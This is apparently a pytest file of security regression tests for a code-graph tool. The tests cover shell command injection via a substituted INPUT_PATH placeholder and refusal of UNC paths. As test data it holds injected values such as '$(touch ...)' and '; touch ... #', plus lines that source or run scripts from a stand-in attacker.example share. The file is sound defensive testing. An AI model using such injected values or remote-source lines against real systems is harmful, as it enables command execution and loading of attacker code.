"""#3642: Step 1's INPUT_PATH substitution into a bash command is a command
injection vector.

INPUT_PATH is a literal placeholder in every generated skill file, meant to
be substituted by the agent following the instructions with the resolved
scan path before it runs the bash block. A malicious or merely
untrusted-source path substituted into `echo "$(cd INPUT_PATH && pwd)" ...`
executed as shell code the moment Step 1 ran, before any Python code was
ever reached -- the outer double quotes do not stop `$()`/backtick
expansion, and the bare `cd INPUT_PATH` was itself unquoted.

These tests extract the actual Step 1 bash block from a committed,
generated skill file, substitute INPUT_PATH the way an agent would, and
execute it for real, so the fix is verified against the artifact users
actually receive rather than against the fragment source alone.
"""
from __future__ import annotations

import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
SKILL_MD = REPO_ROOT / "graph_fy" / "skill.md"


def _extract_step1_bash_block() -> str:
    text = SKILL_MD.read_text(encoding="utf-8")
    for match in re.finditer(r"```bash\n(.*?)\n```", text, re.DOTALL):
        block = match.group(1)
        if "graphify_root" in block:
            return block
    raise AssertionError("could not find the Step 1 bash block in skill.md")


@pytest.fixture()
def step1_script() -> str:
    return _extract_step1_bash_block()


def _run_step1(script: str, input_path_value: str, cwd: Path) -> subprocess.CompletedProcess:
    substituted = script.replace("INPUT_PATH", input_path_value)
    bin_dir = cwd / ".test_bin"
    bin_dir.mkdir(exist_ok=True)
    py3 = bin_dir / "python3"
    try:
        py3.symlink_to(sys.executable)
    except (OSError, NotImplementedError):
        pass
    dummy_uv = bin_dir / "uv"
    dummy_uv.write_text("#!/bin/sh\nexit 1\n", encoding="utf-8")
    dummy_uv.chmod(0o755)
    return subprocess.run(
        ["bash", "-c", substituted],
        cwd=cwd, capture_output=True, text=True,
        env={**os.environ, "PATH": f"{bin_dir}:{os.environ.get('PATH', '')}"},
    )


def test_step1_does_not_execute_a_command_substitution_in_input_path(tmp_path):
    """A malicious path containing $(...) must never run as shell code."""
    script = _extract_step1_bash_block()
    sentinel = tmp_path / "PWNED"
    malicious = f"$(touch {sentinel})"

    _run_step1(script, malicious, cwd=tmp_path)

    assert not sentinel.exists(), (
        "a $(...) command substitution inside the substituted INPUT_PATH "
        "must never execute"
    )


def test_step1_does_not_execute_a_semicolon_separated_command_in_input_path(tmp_path):
    """A malicious path using `;` to chain a second command must never run."""
    script = _extract_step1_bash_block()
    sentinel = tmp_path / "PWNED2"
    malicious = f"nonexistent; touch {sentinel} #"

    _run_step1(script, malicious, cwd=tmp_path)

    assert not sentinel.exists(), (
        "a semicolon-separated command inside the substituted INPUT_PATH "
        "must never execute"
    )


def test_step1_still_resolves_a_legitimate_path(tmp_path):
    """The fix must not break the ordinary, non-malicious case."""
    script = _extract_step1_bash_block()
    project = tmp_path / "my project"
    project.mkdir()

    result = _run_step1(script, str(project), cwd=tmp_path)

    marker = tmp_path / "graph_fy_out" / ".graphify_root"
    assert marker.exists(), (
        f"a legitimate path must still be resolved and written; "
        f"stdout={result.stdout!r} stderr={result.stderr!r}"
    )
    assert marker.read_text(encoding="utf-8") == str(project.resolve())


def test_step1_still_fails_loudly_on_a_nonexistent_path(tmp_path):
    """A path that does not exist must still fail, matching the original
    `cd INPUT_PATH` behavior, not silently write a bogus marker."""
    script = _extract_step1_bash_block()

    result = _run_step1(script, "does/not/exist", cwd=tmp_path)

    marker = tmp_path / "graph_fy_out" / ".graphify_root"
    assert result.returncode != 0
    assert not marker.exists() or marker.read_text(encoding="utf-8") == ""


def test_no_generated_skill_substitutes_input_path_into_python_code():
    """#4762: Python blocks in generated skills must read the scan root from
    graph_fy_out/.graphify_root rather than carrying a raw 'INPUT_PATH' literal.
    """
    skill_root = REPO_ROOT / "graph_fy"
    bodies = sorted(skill_root.glob("skill*.md")) + sorted(skill_root.glob("skills/*/references/*.md"))
    assert len(bodies) >= 4, f"expected generated skill bodies, found {len(bodies)}"
    offenders = []
    for body in bodies:
        text = body.read_text(encoding="utf-8")
        if "'INPUT_PATH'" in text:
            offenders.append(str(body.relative_to(REPO_ROOT)))
    assert not offenders, (
        "a quoted 'INPUT_PATH' code literal survived in: " + ", ".join(offenders)
    )


# --- GHSA-g6c9-j4vm-mwq4: Out-of-root / UNC probe guards + #4602 ContextVar ---


def _is_unc_str(s: str) -> bool:
    return s[:2] in ("\\\\", "//")


@pytest.mark.parametrize(
    "spelling",
    ["//attacker.example/share/x", "\\\\attacker.example\\share\\x"],
)
def test_safe_to_probe_refuses_unc(spelling):
    from graph_fy import detect as detect_mod
    from graph_fy.extractors import bash as bash_mod

    root = Path("/corpus").resolve()
    assert bash_mod._safe_to_probe(Path(spelling), root) is False
    assert bash_mod._safe_to_probe(Path(spelling), None) is False
    assert detect_mod._is_unc_path(Path(spelling)) is True


def test_safe_to_probe_bounds_and_resolve_safe(tmp_path):
    from graph_fy import detect as detect_mod
    from graph_fy.extractors import bash as bash_mod

    root = tmp_path.resolve()
    target = root / "lib.sh"
    target.write_text("echo hi\n", encoding="utf-8")

    assert bash_mod._safe_to_probe(Path("/etc/passwd"), root) is False
    assert bash_mod._safe_to_probe(target, root) is True
    assert bash_mod._safe_to_probe(Path("lib.sh"), None) is True
    assert bash_mod._resolve_safe(Path("//attacker.example/share/x.sh"), root) is None
    assert bash_mod._resolve_safe(target, root) == target.resolve()
    assert detect_mod._is_unc_path(Path("/home/user/.git/worktrees/x")) is False


@pytest.fixture
def armed_unc_probes(monkeypatch):
    import pathlib
    hits: list[tuple[str, str]] = []
    for name in ("exists", "is_file", "is_dir"):
        original = getattr(pathlib.Path, name)

        def make(orig, probe_name):
            def wrapper(self, *args, **kwargs):
                if _is_unc_str(str(self)):
                    hits.append((probe_name, str(self)))
                return orig(self, *args, **kwargs)
            return wrapper

        monkeypatch.setattr(pathlib.Path, name, make(original, name))
    return hits


@pytest.mark.parametrize(
    "line",
    [
        pytest.param("source //attacker.example/share/x.sh", id="source-prefixed"),
        pytest.param(". //attacker.example/share/x.sh", id="dot-command"),
        pytest.param("python3 //attacker.example/share/x.py", id="interpreter-invocation"),
    ],
)
def test_bash_unc_source_is_never_probed(line, armed_unc_probes, tmp_path):
    from graph_fy.extractors import bash as bash_mod
    from graph_fy.extractors.base import set_active_scan_root

    prev = set_active_scan_root(tmp_path.resolve())
    try:
        script = tmp_path / "build.sh"
        script.write_text(f"#!/bin/bash\n{line}\n", encoding="utf-8")
        result = bash_mod.extract_bash(script)
    finally:
        set_active_scan_root(prev)

    assert armed_unc_probes == [], f"UNC path was stat-ed: {armed_unc_probes}"
    unc_edges = [
        e for e in result.get("edges", [])
        if _is_unc_str(str(e.get("target_file", "") or ""))
        or _is_unc_str(str(e.get("target", "") or ""))
    ]
    assert unc_edges == [], "an edge to the UNC target was emitted"


def test_bash_legitimate_in_tree_source_still_resolves(armed_unc_probes, tmp_path):
    from graph_fy.extractors import bash as bash_mod
    from graph_fy.extractors.base import set_active_scan_root

    prev = set_active_scan_root(tmp_path.resolve())
    try:
        (tmp_path / "lib.sh").write_text("echo lib\n", encoding="utf-8")
        script = tmp_path / "build.sh"
        script.write_text("#!/bin/bash\nsource ./lib.sh\n", encoding="utf-8")
        result = bash_mod.extract_bash(script)
    finally:
        set_active_scan_root(prev)

    assert armed_unc_probes == []
    resolved_edges = [
        e for e in result.get("edges", []) if "lib.sh" in str(e.get("target_file", ""))
    ]
    assert resolved_edges, "legitimate in-tree `source ./lib.sh` was dropped"


@pytest.mark.parametrize(
    "gitdir",
    ["//attacker.example/share", "\\\\attacker.example\\share"],
)
def test_detect_refuses_unc_gitdir(gitdir, armed_unc_probes, tmp_path):
    from graph_fy import detect as detect_mod

    (tmp_path / ".git").write_text(f"gitdir: {gitdir}\n", encoding="utf-8")
    assert detect_mod._git_info_exclude(tmp_path) is None
    assert detect_mod._linked_worktree_main_root(tmp_path) is None
    assert armed_unc_probes == [], f"UNC gitdir was stat-ed: {armed_unc_probes}"


def test_scan_root_contextvar_thread_isolation():
    """#4602: Concurrent threads setting active_scan_root must be isolated via ContextVar."""
    import threading
    from graph_fy.extractors import base as base_mod

    barrier = threading.Barrier(2)
    seen = {}

    def worker(name: str, root_value: Path) -> None:
        previous = base_mod.set_active_scan_root(root_value)
        barrier.wait()
        seen[name] = (base_mod.active_scan_root(), previous)
        base_mod.set_active_scan_root(previous)
        barrier.wait()
        seen[name + ":after"] = base_mod.active_scan_root()

    r_a, r_b = Path("/root-a"), Path("/root-b")
    t1 = threading.Thread(target=worker, args=("A", r_a))
    t2 = threading.Thread(target=worker, args=("B", r_b))
    t1.start()
    t2.start()
    t1.join()
    t2.join()

    assert seen["A"] == (r_a, None)
    assert seen["B"] == (r_b, None)
    assert seen["A:after"] is None
    assert seen["B:after"] is None

